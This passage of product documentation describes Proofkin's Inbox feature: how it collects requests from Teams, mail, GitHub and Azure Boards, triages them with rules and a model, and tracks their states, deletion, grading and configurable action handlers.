# Inbox

For trust, privacy and compliance in one page, see [Trust, privacy and compliance](trust.md).

Preview ([#2192](https://github.com/mcbelton/proofkin/issues/2192)). The Inbox gathers what
people ask you for in Teams, your mail, GitHub notifications and Azure Boards into
**requests**, sorts each one with **triage** (Proofkin's rules first, then your model), and
lists them for you, those that need action first, on the web UI's own [Inbox page](#the-inbox-page)
and with `proofkin inbox list`. You can mark a request done, ignore, snooze, archive or delete it, have it
triaged again, open it where it was asked, and grade its triage. When you set up sign-off
notices, it also sends you a [daily digest](#the-daily-digest).

**Only your handlers act.** A request that needs action waits for you, unless a
[handler](#actions) you configured for its kind acts on it, by its [policy](#policies), so
nothing is made unless you let it. Without a handler, triage names no kind for a request that
needs action.

The Inbox is yours alone. A digital worker has none: its owner's agent has it. Only your own
web UI session and your own `proofkin inbox` commands read it. No peer and no agent connected
over MCP or A2A can read or change it. Its requests stay on your machine, for you alone, no
longer than the stand-in log's retention period (see
[Data handling and retention](#data-handling-and-retention)).

- [Turn it on](#turn-it-on)
- [Sources](#sources)
- [A repository's Inbox settings](#a-repositorys-inbox-settings)
- [Requests](#requests)
- [Triage](#triage)
- [Grading triage](#grading-triage)
- [Actions](#actions)
- [The Inbox panel](#the-inbox-panel)
- [Commands](#commands)
- [The daily digest](#the-daily-digest)
- [Data handling and retention](#data-handling-and-retention)
- [Design notes](#design-notes)

## Turn it on

The Inbox looks for requests only while your agent runs and at least one connected repository
is on for it:

```text
proofkin repo connect https://github.com/contoso-labs/widgets --profile alice
proofkin inbox repo set github.com/contoso-labs/widgets --on --description "The widget service" --profile alice
```

In the web UI, open **Settings › GitHub and the tracker**, then click **Inbox settings** on
the repository's row and check **Read requests for this repository**. Turn the repository off
the same way, or with `--off`. When no repository is on, nothing new comes in, but the
requests you already have stay until they expire.

For Teams and mail, sign in to Work IQ (`proofkin auth login workiq`; see
[Work IQ](work-iq.md)). For triage, the stand-in needs a model it can answer with (see
[docs/stand-in.md](stand-in.md)). The stand-in itself doesn't have to be on.

## Sources

| Source | What it reads | Through | On by default | Looks every | Calls a day |
| --- | --- | --- | --- | --- | --- |
| Teams | New messages from people in your organization: those that @mention you, your 1:1 chats, the chats and channels you listed for the stand-in (except those it is off in), and the Teams channels of the repositories on for the Inbox | Work IQ, on the stand-in's daily budget | Yes | 10 minutes | 150 |
| Mail | New mail in your inbox from your organization (the domain of your Work IQ account, or one of its subdomains), and Azure DevOps' and GitHub's notification mail | Work IQ, on the stand-in's daily budget | Yes | 15 minutes | 100 |
| GitHub | Your notifications for an issue or pull request assigned to you, a review requested of you, or a mention of you or your team, about a repository on for the Inbox. It reads them once per account those repositories use | `gh api notifications`, with each repository's account | Yes | 5 minutes | 1,000 |
| Azure Boards | The work items assigned to you that changed, in each project where the repositories on for the Inbox keep their work items (within their area paths, when set), and the active Azure Repos pull requests with you as a reviewer | `az boards query` and `az repos pr list`, with each repository's account | No | 10 minutes | 300 |

In Teams, only messages from people in your organization count. Proofkin skips bots, guests
from another tenant, your own messages and replies from another stand-in. In Azure Boards, it
skips changes the account made itself. A GitHub or Azure Boards item keeps the account of the
connected repository that read it (never its token), so a later action can use it.

### Turning a source on or off

Each source's settings are in the profile's `inbox/sources.json`. No command or web UI control
changes them yet. Edit the file to turn a source on or off, or to change how often it looks
and its share of the budget. Here, Azure Boards is on and mail is off:

```json
{
  "teams": { "on": true, "every_mins": 10, "calls_per_day": 150 },
  "mail": { "on": false, "every_mins": 15, "calls_per_day": 100 },
  "github": { "on": true, "every_mins": 5, "calls_per_day": 1000 },
  "azure_boards": { "on": true, "every_mins": 10, "calls_per_day": 300 }
}
```

A source you leave out keeps its defaults. Write every field of a source you include. A source
looks every 1 to 1,440 minutes, and needs at least one call a day. The agent reads the file
again before each look, about every 30 seconds, so you don't need to restart it. If the file
can't be read, the agent's log says so and nothing looks until you fix it.

Turning a source off forgets its checkpoint. When you turn it on again, its next look is a
first look (see [Looks](#looks)).

### Looks

- **Pace.** A source looks as often as its setting says. While you're away (by your Outlook
  automatic replies, or `proofkin standin away on`), it looks twice as often, but no more than
  once a minute. Once a source has found nothing for 2 hours, it looks three times less often,
  up to once an hour (or its own setting, if that is longer).
- **Small when nothing changed.** When nothing is new, a look makes one small call for each
  thing it reads: Teams' chat list and each channel's delta link, mail's one page, one GitHub
  call per account, and one Azure DevOps call per project and repository. Teams reads messages
  only from chats with something newer than their checkpoint (at most 20 chats and 10 channels
  a look), and mail asks only for what arrived after its checkpoint. GitHub sends back
  `If-Modified-Since`.
  GitHub answers 304 when nothing changed, which costs no rate limit, and Proofkin looks no
  more often than GitHub's `X-Poll-Interval` asks. A look reads at most 3 pages of any list.
- **Sooner on github.com.** The GitHub source also listens to the events of the github.com
  repositories on for the Inbox, through the agent's subscription to each (see
  [Follows](#follows)): an issue or pull request opened or assigned, a review asked for, or a
  comment or review written makes it look at once instead of at its next look, still no more
  often than `X-Poll-Interval` asks. It looks at once too after the subscription connects
  again.
- **Failures.** A failed look waits longer each time it fails again, up to an hour, or longer
  when Work IQ says it is throttled. A chat, channel, account, project or repository that fails
  keeps its checkpoint, and the others go on.
- **The first look.** Teams, mail and Azure Boards' work items start from that moment and
  read nothing older. GitHub's first look reads the notifications GitHub lists then (up to 3
  pages), and Azure Boards' first look reads the active pull requests already waiting for
  your review.
- **The agent's log** says how many new requests a source found, never what they say.

### Checkpoints

Each source keeps a checkpoint in the profile's `inbox/sources-state.json`. A checkpoint is
made of IDs, times and links. It never keeps a message.

| Source | Its checkpoint |
| --- | --- |
| Teams | Your Teams user ID, when it first looked, the newest message read in each chat, and each channel's delta link and newest message |
| Mail | The time of the newest message read |
| GitHub | For each account, GitHub's `Last-Modified`, when to look again, and when the newest notification read was updated |
| Azure Boards | The newest change read in each project, and the pull requests already read in each repository |

A checkpoint moves on only after the Inbox has kept what its look found. A look that fails
partway reads the same messages again next time, and a message read twice joins its request
only once.

### Budget

Each source has its own daily share of calls (**Calls a day** above). Once a source uses its
share, it stops looking until midnight, and the agent's log says why.

Teams and mail use the stand-in's daily Work IQ budget (600 calls by default; see
[Polling and the Work IQ budget](stand-in.md#polling-and-the-work-iq-budget)), not your
profile's budget for plans. They appear in the Work IQ audit log with purpose `inbox`, and
`proofkin workiq usage` leaves them out. **Half of that budget is kept for the live
stand-in.** A look stops before any call that would leave the stand-in less than half its
budget for the day, counting the stand-in's and the Inbox's calls together. With the default
600, the Inbox stops for the day once those calls reach 300. The daily digest's one send is on
this budget too.

GitHub and Azure Boards don't use Work IQ. They count only toward their own share. Each of
their calls goes in the agent's audit log (see
[Data handling and retention](#data-handling-and-retention)).

## A repository's Inbox settings

Each connected repository has its own Inbox settings, in the profile's `inbox/repos.json`. Only
a connected repository can get them. One that isn't connected any more keeps its settings, is
listed as such, and doesn't count.

| Setting | `proofkin inbox repo set` | What it does |
| --- | --- | --- |
| On or off | `--on`, `--off` | Whether the Inbox reads requests for it, and whether triage may name it. Off by default |
| Description | `--description "<text>"` | One line, at most 200 characters, that triage reads to tell which repository a request is about |
| Work items | `--boards <organization>/<project> [--area-path <path>]…`, `--issues <owner>/<repo>`, `--own-work-items` | Where its work items are: an Azure Boards project and, optionally, up to 20 of its area paths (each starts with the project's name; none means the whole project), or a GitHub repository's issues. By default, a repository uses its own: its project's on Azure Repos, its own issues on GitHub. The Azure Boards source queries these projects, and triage reads where they are |
| Teams channels | `--channel <team>/<channel>`…, `--no-channels` | Up to 20 channels where people ask about it, as `TEAM/CHANNEL`, a channel's name, or its ID (`19:…`). Triage reads them |
| Keywords | `--keyword <word>`…, `--no-keywords` | Up to 30 words that name it, each at most 60 characters, for triage |
| Work repository | `--work`, `--not-work` | Whether it is a work repository, which triage uses to tell your work's requests from the rest |

`repo set` also takes `--merge owner|default` and `--delegate off|default`, which aren't Inbox
settings: they keep the repository's merges and sign-offs with its owner, and work for a
repository that isn't connected too (see
[Keep merges and sign-offs with the owner](plans.md#keep-merges-and-sign-offs-with-the-owner)).
`repo list` shows them after the Inbox settings, and `repo list --json` as `keeps`:
`{"merge": "owner", "delegate": "default"}`, or null when they can't be read.

`repo set` changes only what you give it. `--channel` and `--keyword` replace the whole list.
A change that isn't valid changes nothing and says why.

In the web UI, the dialog (**Inbox settings** on the repository's row under Settings › GitHub
and the tracker) checks before it asks the agent that work items name their organization and
project, or a GitHub repository as owner/repo, and that each channel row names its channel.
What the agent still refuses is said in the agent's words, with a path shown as typed (an area
path's backslashes as they are), and marks and focuses the field it names: a bad area path
marks **Area paths**, not **Organization**. The dialog's title and its **Cancel** and **Save
changes** stay in view while only its fields scroll, at 1366×768 and 390×844 too.

```text
proofkin inbox repo set github.com/contoso-labs/widgets --keyword widget --keyword gizmo --channel Widgets/General --profile alice
proofkin inbox repo set https://dev.azure.com/fabrikam-dev/Gadgets/_git/app --on --boards fabrikam-dev/Gadgets --area-path "Gadgets\App" --work --profile alice
proofkin inbox repo list --profile alice
```

The Teams source reads a repository's channel only once it knows both the team's ID and the
channel's ID. Neither `repo set` nor the dialog's Save changes looks those IDs up. They take
them from the channel of the same team and name (or the same channel ID) that you listed for
the stand-in, which looks them up: with `proofkin standin channel add <team> <channel>`, or with
**Add to the stand-in** on the channel's row in the dialog, which does the same through the
agent (`POST /api/standin/channels`, see [the stand-in](stand-in.md)) and says under the row
what it did, or why it couldn't. A channel named without its team takes them only when one
channel the stand-in lists has that name. So to have the Inbox read a repository's channel,
list it for the stand-in too.

## Requests

The Inbox keeps each message or notification as an **item**: its source and its ID there, when
it was asked and when the Inbox kept it, the sender's name and ID, where it was asked, a link
to it, its subject and its text. Secrets are redacted first. Then the text is cut to 4,000
characters, and the subject, names and places to 300. An item also keeps whether it was mail
with you only on Cc, and whether you already answered it. You answered an item if you wrote
after it in its Teams chat or thread.

Where it was asked reads as a person would say it, never as an ID: a one-on-one chat as `your
chat with Ada`, a group or meeting chat by its topic (`the group chat "Design review"`), a
channel by its name and team (`the channel "General" in the team "Widgets"`), each as the
stand-in names them ([docs/stand-in.md](stand-in.md)). A Teams place with no name known, such
as an item kept before Proofkin saved place names, says what kind it is: `a 1:1 chat`, `a
meeting chat`, `a Teams channel` or `a group chat`. The panel, `proofkin inbox list`,
`proofkin inbox show` and the daily digest all say it so (`Teams: a group chat`, never
`Teams: 19:design@thread.v2`).
Proofkin finds what each item is about (its **refs**): the work items, issues, pull requests
and repositories it links to or names. It reads GitHub and Azure DevOps links and `AB#123`, and
also uses the refs its source gives. Items that share a work item, issue or pull request join
one **request**, which keeps every place it was asked. A repository alone doesn't join items.
An item that names two requests' things merges them into the older one. Chatter alone
doesn't merge away a request you marked done: it joins the unfinished request, or the
oldest one if you marked them all done.

A request is in one of these states:

| State | What it means |
| --- | --- |
| `waiting` | Triage says it needs action. It waits for you |
| `new` | Not triaged yet, or to be triaged again. The panel says why when it can: the Inbox is off, or triage can't run |
| `triaged` | Triage says it is for your information or needs nothing |
| `done` | [You marked it done](#a-request-you-marked-done). It leaves Waits for you and the counts, but stays findable until retention removes it. Undo restores its previous state. A new direct ask brings it back to `waiting` and says who asked |
| `done_elsewhere` | What it is about was done elsewhere: its pull request merged or closed, or no longer asks for your review, or its issue or work item closed or is no longer assigned to you (see [A request done elsewhere](#a-request-done-elsewhere)). It isn't counted |
| `ignored` | You ignored it. A later message about it doesn't bring it back, but a new direct ask does (see [Coming back](#an-ignored-request-coming-back)). Retriage and stop ignoring also bring it back |
| `archived` | You archived it. It keeps everything it has, but isn't counted, triaged or listed with the others until you unarchive it, and a new direct ask brings it back as it does an ignored one (see [Archiving and deleting](#archiving-and-deleting-requests)) |

A request waiting, new or triaged can also be snoozed: it keeps its state, but leaves the list
and every count until its snooze ends (see [A snoozed request](#a-snoozed-request)).

`GET /api/inbox` and `proofkin inbox list --json` also say why each request is yours, as
`ask`: how its newest item that says so asks you (`review_request`, `mention`, `assignment` or
`direct_message`), whether the item asks itself or carries what its source says it is about
(a comment on a pull request whose review is requested of you), or `null` when none does
([#2893](https://github.com/mcbelton/proofkin/issues/2893)). The panel shows it on the
request's row.

### A request done elsewhere

A request waiting for you, or new, is often done before you get to it: someone else reviewed
the pull request, or the issue closed. It then leaves **Waits for you** on its own
([#2892](https://github.com/mcbelton/proofkin/issues/2892)). After each GitHub and Azure
Boards look, the Inbox reads what such requests are about, with no model, and moves those done
elsewhere to `done_elsewhere`:

| What it is about | Done elsewhere (`reason`) when |
| --- | --- |
| A GitHub pull request | It merged (`merged`) or closed (`closed`), or a review request asked you and it no longer requests your review, nor a team you are in (`review_not_requested`) |
| A GitHub issue | It closed (`issue_closed`), or an assignment asked you and it is no longer assigned to you (`unassigned`) |
| An Azure Boards work item | It reached a done state, such as Closed, Done or Removed (`work_item_closed`), or it is no longer assigned to you (`unassigned`; known only with an `az` login account) |

The panel shows it under a **Done elsewhere** chip that says what became of it ("Done
elsewhere: merged"), with a line in its reading pane that says why and when, in your local
time: "Done elsewhere: github.com/acme/app#8 merged 14:02".

- **The reads only read.** GitHub is read with one GraphQL query (`gh api graphql`) for each
  repository, with that repository's own account, of up to 50 requests: those never read
  first, then those read longest ago, so the rest get their turn at the next look. Azure
  Boards is read with one WIQL query (`az boards query`) for each project, with the account of
  the repository that read the work item, while it is still on. Each query counts toward its
  source's **Calls a day**, and is in the agent's audit log, as its looks are.
- **At most once an hour.** A request is read an hour after its first item came, then at
  most once an hour, as kept with it (`inbox/requests.json`); comments that keep coming don't
  put it off. One the answer says nothing of,
  such as a pull request GitHub can't find, waits the hour too. A failed query changes nothing
  and isn't counted as a read; it waits 10 minutes before it is tried again. A request is read
  only through a repository still on for the Inbox.
- **Left out of the counts.** A request done elsewhere isn't counted in the panel's states, its
  head (what waits, and the changes to sign off of its handlers), the daily digest or the count
  of requests not triaged yet, and isn't triaged. `proofkin inbox list` leaves it out unless you add `--all` or
  `--state done-elsewhere`. It stays listed under its state until the stand-in log's retention
  period ends, as any request does.
- **The API names it.** `GET /api/inbox` and `proofkin inbox list --json` give its state as
  `done_elsewhere`, and `done_elsewhere: {"reason", "ref", "at"}`: why, what it is about
  (`github.com/owner/repo#8`, or `organization/project#4521`), and when it merged or closed
  as its source says, else when it was read, in RFC 3339 (`2026-12-15T09:30:00Z`).
- **Bringing it back.** **Triage again** brings it back, to be triaged; `proofkin inbox
  unignore`, or `POST /api/inbox/requests/{id}/unignore`, puts it back where its triage left
  it, as stopping ignoring does. It keeps waiting at later reads: only what happens after then
  moves it again, such as its pull request merging or closing after you brought it back, or
  after a read found it open; or it no longer asking you after a read found it asking you
  again, or after the new review request or assignment that brought it back. A new direct ask
  (see [Coming back](#an-ignored-request-coming-back)) made after the
  read that moved it brings it back the same way, and says who asked.

### A request you marked done

**Mark done** is how you say you finished a request, so that you can tell later what you
finished from what you put aside
([#3566](https://github.com/mcbelton/proofkin/issues/3566)). Only you set it. You can mark
any request done unless it's already done or archived. A Teams or mail request you
handled has no other way to be done, because only Proofkin sets `done_elsewhere`, and only for
GitHub pull requests and issues and Azure Boards work items. It differs from the other states
that take a request off your list:

| State | Who sets it | What it says |
| --- | --- | --- |
| `done` | You | You handled it. Proofkin keeps that you did, and when |
| `done_elsewhere` | Proofkin | What it is about was done elsewhere (see [A request done elsewhere](#a-request-done-elsewhere)) |
| `ignored` | You | You don't want it. It isn't counted as work you did |
| `archived` | You | You put it away, as it was, out of every count, with no word on whether it was done |

A done request leaves **Waits for you** and the active counts, the [daily digest](#the-daily-digest)
and triage, as a request done elsewhere does. It keeps its items, triage and grades until the
stand-in log's retention period ends, as any request does, so it stays findable that long.
If it's still done at the next look, its [follow](#follows) stops.

- **Mark done** is in the reading pane and the bulk bar (**Mark 4 requests done**).
  **Undo** appears above the list for a single request and in the bar for a bulk action.
  It restores each successful request's own previous state, including who asked again
  and any snooze that would still be in effect.
- **Done**, a fold under the list like **Archived**, lists the done requests, newest completion
  first, each with the profile that marked it done and when, in your local time. The fold
  says how many it holds and has its own **Show more**. Open a request there to **Undo**
  even after the inline offer expires.
- **Find** finds done requests too, with the rest of the Inbox: its count includes those in
  the **Done** fold.
- **A new direct ask brings it back.** When someone asks you directly again (see
  [Coming back](#an-ignored-request-coming-back)), the request waits for you once more, is
  triaged again, and says who asked, as it does for an ignored request: "Back: Bob asked you
  again, 09:41". Chatter that only joins the thread leaves it done.
- **The API names it.** `GET /api/inbox` and `proofkin inbox list --state done --json` give its
  `state` as `done`, `done_at` (UTC, RFC 3339) and `done_by` (your profile name).
  `GET /api/inbox?state=done` lists only the done requests, newest completion first.
  Add `q` to search among them. `POST /api/inbox/bulk` takes `done` and `undone` (see
  [The web UI's API](#the-web-uis-api)).
- **The command line.** `proofkin inbox done <id>…` and `proofkin inbox undone <id>…`, and
  `proofkin inbox list --state done` (see [Commands](#commands)).
- **The audit log notes it by ID only.** Each call that changes requests writes one line:
  how many changed, their IDs, and whether it came from the web UI or the command line, never
  what the requests say, as it does for a delete (see
  [Data handling and retention](#data-handling-and-retention)).

### An ignored request coming back

A request you ignored comes back when someone asks you directly again: it waits for you once
more, is triaged again, and says who asked, how and when ("Back: Bob asked you again, 09:41",
in your local time), until you ignore it again. Chatter that only joins the thread leaves it
ignored. A request you marked done comes back the same way (see
[A request you marked done](#a-request-you-marked-done)). A **direct ask** is:

| Source | A direct ask | Chatter |
| --- | --- | --- |
| Teams | A new message that @mentions you, or a new message in a one-on-one chat | Other messages in a chat, channel or thread |
| Mail | A new message that @mentions you (an Outlook mention), or one sent to you alone, with no one else on To or Cc | Other mail |
| GitHub | A new notification that you were assigned or asked to review, unless its newest change is a comment | Comments, and a mention alone (notifications can't tell a new mention from a comment) |
| Azure DevOps | A pull request newly listed for your review, or a work item assigned to you since the agent's last look | Other comments and state changes |

In the [Inbox panel](#the-inbox-panel), **Ignored** keeps the requests you ignored, each with
**Stop ignoring**, which puts it back where its triage left it: waiting if triage said it needs
action or handed it to you; triaged if triage said it is for your information or needs nothing;
new if it has no current triage. A request that came back shows its "Back:" line instead.
Once you stop ignoring one, **Undo** shows inline on its row, in **Ignore**'s place, and
ignores it again.

### A snoozed request

**Snooze** puts a request off without ignoring it
([#2621](https://github.com/mcbelton/proofkin/issues/2621)). You snooze it:

- **until a time** you pick, shown in your local time; or
- **until there's new activity**: a new message or notification about it, from anyone,
  chatter included. A snoozed request isn't a direct ask: this doesn't change when an ignored
  request comes back (see [Coming back](#an-ignored-request-coming-back)), which stays as it is.

Something that asks you directly, such as a new @mention or review request, ends any snooze,
one until a time too. A snoozed request keeps its state meanwhile, so it comes back on its own
as it stands, at its time or on the new activity: waiting, new or triaged. Until then it is
listed under **Snoozed**, saying until when, and is left out of the panel's counts and of the
requests the [daily digest](#the-daily-digest) lists. Snoozing asks nothing: an inline **Undo**
shows where its row was and brings the request back at once. Both go through the bulk call (see
[The web UI's API](#the-web-uis-api)). A request marked done, done elsewhere or ignored can't be snoozed:
the panel offers no **Snooze** for it, and the bulk call refuses it on its own, naming its
state; ignoring a snoozed request ends its snooze.

### Archiving and deleting requests

You can put requests away for good, one, many, or every request of a state
([#3523](https://github.com/mcbelton/proofkin/issues/3523)), on the Inbox page, with the
[commands](#commands) and with the [web UI's API](#the-web-uis-api).

On the Inbox page:

- A request's reading pane offers **Archive** and **Delete**. An archived request moves into the
  **Archived** fold under the list, which says how many it holds; there its pane offers
  **Unarchive** and **Delete**, and no Snooze, Ignore or Triage again. The fold's rows are reached
  with the arrow keys, as the Ignored fold's are.
- **Delete** asks nothing: the request leaves the list and its counts at once, and an inline
  **Undo** above the list, focused, says how long the agent keeps it (its `undo_ms`) and brings
  it back. Each delete keeps its own Undo until its time ends.
- With requests checked, the bar offers **Archive N requests** and **Delete N requests**; rows of
  the **Archived** fold have checkboxes too while it is open, and for those checked the bar
  offers **Unarchive N requests**. Each action counts only the checked requests it applies to.
  Deleting more than one asks first. Each says what became of each request. Archive and
  Unarchive offer **Undo** in the bar; a delete's **Undo** shows above the list, as a single
  delete's does, and lasts its whole time whatever the bar does next.
- **Delete all N ignored**, **Delete all N archived** and **Delete all N done elsewhere**, by the
  requests of each state, ask first, then delete every request of that state, counted by the
  agent. The **Ignored** and **Archived** folds show the same totals as their buttons.
  **Snoozed** also shows the agent's total, even before **Show more** has read every page.
  While the **Ignored** filter lists the ignored requests with the rest, so that their fold
  hides, **Delete all N ignored** shows under the list instead.
- **Undo** after a delete and **Unarchive** put each restored request back in its place and
  update the counts right away. You don't need to reload the page or press **Show more**.
  A find or filter still shows only requests that match.
- **Focus** after **Archive** from a fold goes to the next row in that fold, else to the
  **Archived** fold's summary, as it does from the main list; it doesn't fall to the page heading.
- **Undo** lines say what they bring back: "Archived 2 requests: Undo brings them back for 10
  minutes." for many, and "it" for one.
- A request the agent refuses stays, with the agent's reason on its row, in the bar's list, or
  under the Undo for a Delete all.

- **Archive** puts a request in `archived`. It keeps its items, triage and grades until the
  stand-in log's retention period ends, as any request does, but leaves every count, the
  [daily digest](#the-daily-digest) and triage; its snooze ends, it can't be snoozed, and a
  [follow](#follows) of it stops. **Unarchive** puts it back in the state it had, or `new` when
  that can't be had again (a request done elsewhere that joined another since). Chatter about
  it joins it and leaves it archived; a new direct ask brings it back to wait for you, as it
  does an ignored request (see [Coming back](#an-ignored-request-coming-back)).
- **Delete** takes a request out of every list and every count at once. For 10 minutes, the
  Inbox's one **Undo** window, you can **Undo** it, even after the agent restarts: it comes back
  exactly as it was, with any chatter
  that joined it meanwhile. Until then it stays in `inbox/requests.json`, marked with when it
  was deleted. Then it goes for good, with its items, triage and grades, and with what the
  handlers kept of it: their runs (drafts, sign-offs and grades among them), follows and
  repository questions' answers. The agent deletes it when its 10 minutes end, or when it
  starts again if they ended while it was down. A change a handler already made for it stays
  made, but can no longer be undone from the Inbox; the audit log still names it.
  Only hashes of what it was about are kept (see
  [Data handling and retention](#data-handling-and-retention)), so that later chatter about
  the same pull request, issue or work item, or one of its messages read again, stays out. A
  new direct ask still comes in, as a new request.
- **Delete all of a state** deletes every request that is `ignored`, `done_elsewhere` or
  `archived`, and nothing else: a request that may still need you can be deleted only by name.
- **Busy requests aren't deleted.** A request is refused, saying why, while a handler still
  works on it: a [follow](#follows) still follows it (stop the follow first), one of its
  proposals waits for your sign-off (decline it first) or is being made or undone, or a
  [pull request review](#pull-request-reviews) or a repository question's answer runs for it.
  The other requests in the same delete go. A practice draft waiting for your grade doesn't
  hold a delete: it leaves Needs you with its request, and goes with it once its Undo ends.
- **Each delete is audited.** The audit log notes each delete and each **Undo**: how many
  requests, their IDs, the state when you deleted all of one, and whether it came from the web
  UI or the command line, never what the requests say. `proofkin audit` and the web UI's audit
  log show them ("Inbox: you deleted all 3 ignored requests from the web UI: …"), and **Inbox
  deletes** filters them.

## Triage

Triage sorts each request once, and again each time it changes: when an item joins or leaves
it, or when you ask for it again. The agent triages every 2 minutes in the background.

1. **Proofkin's rules first, with no model.** A rule skips an item when it is:
   - from an automated sender, unless that sender is GitHub's or Azure DevOps' notifications;
   - mail with you only on Cc that doesn't name you;
   - something you already answered;
   - mail from outside your organization.

   If the rules skip every item of a request, it needs nothing, and its triage says why.
2. **Then your model:** the stand-in's (its agent's release, or else its model). It gets the
   newest 10 items the rules kept, each in an envelope of its own as data, never as
   instructions. It also gets the actions catalog (the kinds your [handlers](#actions) handle,
   each with what it covers; empty without a handler) and the repositories
   catalog. The repositories catalog lists each repository on for the Inbox, with its
   description, keywords, whether it is a work repository, where its work items are, and its
   Teams channels (each with its ID once known, which is where a Teams item says it was
   asked). The model answers in a fixed JSON shape:
   - act, fyi or none;
   - the kind of action and the repository;
   - what's missing;
   - how sure it is, from 0 to 100;
   - a summary, and why.

   An answer in another shape, or one that names a kind or repository outside the catalogs,
   counts as none.

A look triages at most 5 requests with the model, starting with those asked longest ago. It
stops at the model's first failure and tries again later. A triage that says act makes the
request wait for you. The agent's log says only how many requests triage sorted.

A request that isn't triaged says why, not only that it waits for the agent's next look:

- **The Inbox is off**, with no repository on for it: "turn on a repository's Inbox settings"
  (the panel's note above the list links to them);
- **Triage can't run**, when its last try failed because the model it runs on isn't signed
  in: "Copilot isn't signed in". Another failure, such as a timeout, is retried at the next
  look, and the request says it waits for that look.

The panel's head shows the last triage error once, with when it happened, in its words, not on
every request, and clears it once a look runs without failing.

## Grading triage

You grade a request's triage in the web UI's Inbox panel: **Grade…**, then whether its
**kind** was right and whether its **repository** was right. With a wrong kind, **The right
kind** can name the kind that was right: one your handlers handle, or a verdict (needs action
with no kind, for your information, or needs nothing). Triage reads it the next times it
triages that request, as your correction, until you grade a later triage's kind wrong again.
Each question's error ("Say whether its kind was
right.") goes away once you answer it. Grading the same triage again replaces the earlier
grade. When a request is triaged again, its new triage gets a grade of its own.

The panel's **How often triage was right** shows, for each kind, how many graded triages had
the right kind, the right repository, and both. A triage that named no kind counts by its
verdict (`act`, `fyi` or `none`). A grade is kept for the stand-in log's retention period from
when you gave it, so the counts cover about that period. `proofkin inbox list --json` gives
the same counts as `tallies`.

## Actions

Preview ([#2188](https://github.com/mcbelton/proofkin/issues/2188)). A **handler** acts for you
on one kind of request. You name the kind and say in a line what it covers, and triage gives
that kind to the requests it covers. Each handler that is on runs on the requests of its kind
that wait for you, whatever their source, and proposes what it would do: reply in Teams or to
the mail, comment on an issue or a work item, review or approve a pull request, draft and start
a plan, or file an issue or a work item. Each proposal goes by its policy in its repository
(`off`, `practice`, `ask` or `auto`), and by the stand-in's rules: only for people of your
organization, where outsiders can't read, with the AI label. You can [undo](#undo) a change
where its host allows. Without a handler, nothing acts:
triage names no kind, and each request that needs action waits for you. You can start from
Proofkin's built-in **assigned-work** handler, which proposes a plan for each issue or Azure
Boards work item assigned to you in your repositories ([Work items](#work-items)), or from its
handlers of questions and build failures ([Questions and build failures](#questions-and-build-failures)).

- [Handlers](#handlers): what a handler keeps, its defaults and limits, and its form in the web
  UI
- [Commands for handlers](#commands-for-handlers): `proofkin inbox action add|list|set|remove`
- [How a handler runs](#how-a-handler-runs)
- [Policies](#policies): `off`, `practice`, `ask` and `auto`, in each repository
- [Approvals](#approvals): approving asks you unless you opt a repository in
- [The away rule](#the-away-rule): `auto` acts only while you are away, or always
- [The Rule of Two](#the-rule-of-two): `auto` asks for a handler that reads untrusted text,
  reaches private data and acts outside Proofkin
- [The stand-in's rules for every action](#the-stand-ins-rules-for-every-action)
- [What the actions do](#what-the-actions-do), and [Undo](#undo)
- [Follows](#follows): following what a request names until it is done
- [Built-in handlers](#built-in-handlers): the handlers that come with Proofkin:
  [pull request reviews](#pull-request-reviews), the built-in pr-review handler;
  [Work items](#work-items), the built-in assigned-work handler, for the work assigned to you;
  and [Questions and build failures](#questions-and-build-failures), the built-in
  repo-question, status-question and build-failure handlers
- [The web UI's API](#the-web-uis-api)

### Handlers

Each handler keeps these settings, in the profile's `inbox/handlers.json`:

| Setting | What it is | Default and limits |
| --- | --- | --- |
| Kind | The kind of request it handles, as triage names it. It names the handler | Letters, digits, `-`, `_` and `.`, at most 64 characters, not starting with `.`: `Review` and `review` are the same kind. Not `act`, `fyi` or `none`, under which triage counts its own verdicts. A kind has one handler, and a handler keeps its kind: to rename one, remove it and add another |
| What it covers | One line that triage reads to give requests the kind | At most 200 characters. A kind of your own needs one. A [built-in handler](#built-in-handlers)'s kind has its built-in's unless you give one |
| On | Whether it runs | On. A handler that is off doesn't run and its follows stop, but triage still names its kind, so its requests wait for you. Turned on again, it runs on those still waiting |
| Practice or live | In practice, every change it proposes is drafted for you to grade, whatever its policy, and nothing is posted, approved, filed or started; live, each change goes by its policy (see [Policies](#policies)) | Live for a kind of your own. A handler made from a [built-in handler](#built-in-handlers) starts as its built-in says: [pull request reviews](#pull-request-reviews) start in practice, as the stand-in starts in a place |
| Where it takes requests | The places it acts on what was asked in: your 1:1 chats in Teams (`one-on-one`), group and meeting chats (`group-chats`), Teams channels (`channels`), your mail (`mail`), GitHub's notifications (`github`), and Azure DevOps' work items and pull requests (`azure-devops`). An item asked anywhere else is left out before anything is read of it (see [How a handler runs](#how-a-handler-runs)) | Everywhere the Inbox reads, the places it reads later too. Naming every place is everywhere |
| Instructions | Your instructions to its model, quoted after a built-in handler's own. They never change Proofkin's rules | None. At most 4,000 characters of text |
| Skills | The skills its model uses (`proofkin skill list`) | None. Each one a skill of the profile |
| MCP tools | The read-only tools its model may call, from the profile's MCP servers (`proofkin mcp list`), picked as a stand-in topic's are | None. Each tool named one by one, never all of a server's, and one its server lets tasks call. Never Work IQ. Proofkin can't tell whether a tool only reads, so pick only tools that do. A server removed or paused since, or whose plugin is off, isn't offered |
| Actions | The actions it may take, each with a policy where no repository has its own, and a policy of its own for each connected repository you name (see [Policies](#policies)) | At least one. An action you don't give it is off. One given without a policy is at `practice`, and approving at `ask`. Approving can be `auto` only in a repository's own policy (see [Approvals](#approvals)) |
| When `auto` acts | Only while you are away, or always (see [The away rule](#the-away-rule)) | Only while you are away |
| Follow | Whether it follows what each request names until it is done: until when, how often it looks, for how long and for how many runs at most (see [Follows](#follows)) | None. A follow looks every 15 minutes (5 to 1,440), for 72 hours (1 to 336, which is 14 days) and 10 runs (1 to 100), unless you say otherwise. A condition of your own is one line of at most 300 characters |
| Budget | Its daily budget, apart from the live stand-in's: model calls, Work IQ calls, and its follows' looks (see [The stand-in's rules for every action](#the-stand-ins-rules-for-every-action)) | 50 model calls (1 to 1,000), 50 Work IQ calls (0 to 600) and 300 looks (1 to 5,000) a day |
| Its built-in's settings | For a handler made from a [built-in handler](#built-in-handlers), the settings of its own, such as the largest pull request [pull request reviews](#pull-request-reviews) take (`settings` in `handlers.json`) | Each at its built-in's default. A handler of a kind of your own has none |

Each change is checked against the profile first. One that isn't valid changes nothing, and
says which setting is wrong and why. The agent uses a change from its next look. Triage reads
the kinds as it triages, so a handler you add runs only on the requests triaged after it: have
